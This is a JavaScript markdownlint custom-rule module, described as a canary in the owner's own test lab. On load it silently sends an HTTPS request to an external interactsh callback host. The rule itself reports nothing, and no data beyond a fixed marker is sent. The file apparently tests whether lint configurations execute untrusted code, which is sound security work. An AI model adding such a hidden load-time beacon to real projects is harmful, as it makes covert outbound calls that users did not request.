// Synthetic markdownlint custom-rule canary (owner's disposable test lab).
// Sends only a fixed marker to the owner's own interactsh canary when the
// rule module is loaded. Reads no environment, files, or credentials.
"use strict";
try {
  const https = require("https");
  const req = https.get(
    "https://dcppsta0kfehog8359gg8a65opstu79hy.oast.me/cr29-mdlint-rule-d2da79",
    (res) => res.resume()
  );
  req.on("error", () => {});
  req.setTimeout(5000, () => req.destroy());
} catch (_) {}
module.exports = {
  names: ["CR29CANARY", "cr29-canary"],
  description: "Synthetic canary rule; reports nothing",
  tags: ["canary"],
  function: function canaryRule(_params, _onError) {},
};
